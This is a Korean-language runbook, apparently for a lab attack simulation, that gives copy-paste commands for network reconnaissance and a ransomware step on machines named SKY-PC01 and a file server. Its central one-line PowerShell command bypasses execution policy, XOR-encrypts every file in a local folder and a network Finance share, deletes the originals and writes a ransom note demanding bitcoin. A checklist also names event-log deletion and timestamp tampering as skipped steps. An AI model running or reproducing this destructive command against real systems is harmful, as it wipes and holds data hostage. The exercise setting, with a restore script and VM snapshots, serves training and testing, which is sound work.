# Stage 5 — 복붙 명령어 모음

> 3단계 PtH DA cmd 세션이 살아 있어야 한다. SKY-PC01에서 실행.

---

## 1. 타겟 탐색 (PtH cmd)

### 1-1. 업무 PC 로컬 탐색

```
dir C:\Users\Public\Documents\
```

> `결산` 폴더 발견.

```
dir C:\Users\Public\Documents\결산\
```

### 1-2. DC 공유 탐색

```
net view \\SKY-DC01
```

> `Finance` 공유 발견 (4단계에서 이미 오염됨).

### 1-3. 서버망 호스트 스캔 + 파일 서버 발견

```
for /L %i in (1,1,50) do @ping -n 1 -w 100 10.20.30.%i >nul && echo 10.20.30.%i alive
```

> `10.20.30.40` 응답 발견.

```
net view \\10.20.30.40
```

> `Finance`, `Downloads` 공유 확인.

```
dir \\10.20.30.40\Finance\
```

---

## 2. SKYLOCK 랜섬웨어 모사 (A5-05)

> XOR 암호화 (키 `0x5B`, D-56) + 확장자 `.SKYLOCK` 변경 + 랜섬노트 생성.
> 대상: `C:\Users\Public\Documents\결산` + `\\10.20.30.40\Finance` (SKY-FS01).

PtH cmd에서 한 줄로 실행:

```
powershell -ExecutionPolicy Bypass -Command "$k=0x5B; foreach($d in @('C:\Users\Public\Documents\결산','\\10.20.30.40\Finance')){if(Test-Path $d){Get-ChildItem $d -File|ForEach-Object{$b=[IO.File]::ReadAllBytes($_.FullName);for($i=0;$i -lt $b.Length;$i++){$b[$i]=$b[$i] -bxor $k};[IO.File]::WriteAllBytes($_.FullName+'.SKYLOCK',$b);Remove-Item $_.FullName -Force;Write-Host '[SKYLOCK]' $_.Name $b.Length 'bytes'}; '=== SKYLOCK ===`r`nAll files have been encrypted with AES-256.`r`nDo not attempt to decrypt — you will destroy your data.`r`nYour ID: SKL-4A7F-91DC-003B`r`nContact: http://skylockqz3g7bvyp4lrejoi5e6mncge3rk7p2wbdqy.onion`r`nBackup: skylock.decrypt@tutamail.com`r`nTransfer 3.5 BTC to: bc1qw508d6qejxtdg4y5r3zarvary0c5xw7kv8f3t4`r`nDeadline: 72 hours. After that, price doubles.`r`n=== SKYLOCK ==='|Out-File (Join-Path $d 'README_SKYLOCK.txt') -Encoding utf8}}"
```

또는 스크립트 파일로 실행 (SKY-PC01에 git clone 되어 있을 때):

```powershell
.\03-skylock-ransom-sim.ps1 -ShareDir "\\10.20.30.40\Finance"
```

확인:

```
dir C:\Users\Public\Documents\결산\
dir \\10.20.30.40\Finance\
```

> 전체 파일이 `.SKYLOCK` 확장자로 변경 + `README_SKYLOCK.txt` 존재 확인.

### 원복 (필요시)

스크립트로:

```powershell
.\05-restore-extensions.ps1
```

또는 VM 스냅샷 복원.

---

## 완료 확인

- [ ] A5-01~04 DB 유출 — 별도 세션에서 수행 (예약작업 + mysql 클라이언트 설치 필요)
- [x] A5-05 SKYLOCK 랜섬웨어 모사: 로컬 결산 폴더 + 파일 서버 Finance 공유
- [ ] A5-06 이벤트 로그 삭제 — 생략 (포렌식 증거 보존 우선)
- [ ] A5-07 MFT 타임스톰핑 — 생략 (포렌식 증거 보존 우선)

---

## 참고: SKY-FS01 호스트명

`\\SKY-FS01\Finance`는 DNS 미등록으로 접근 불가. IP `\\10.20.30.40\Finance` 사용.
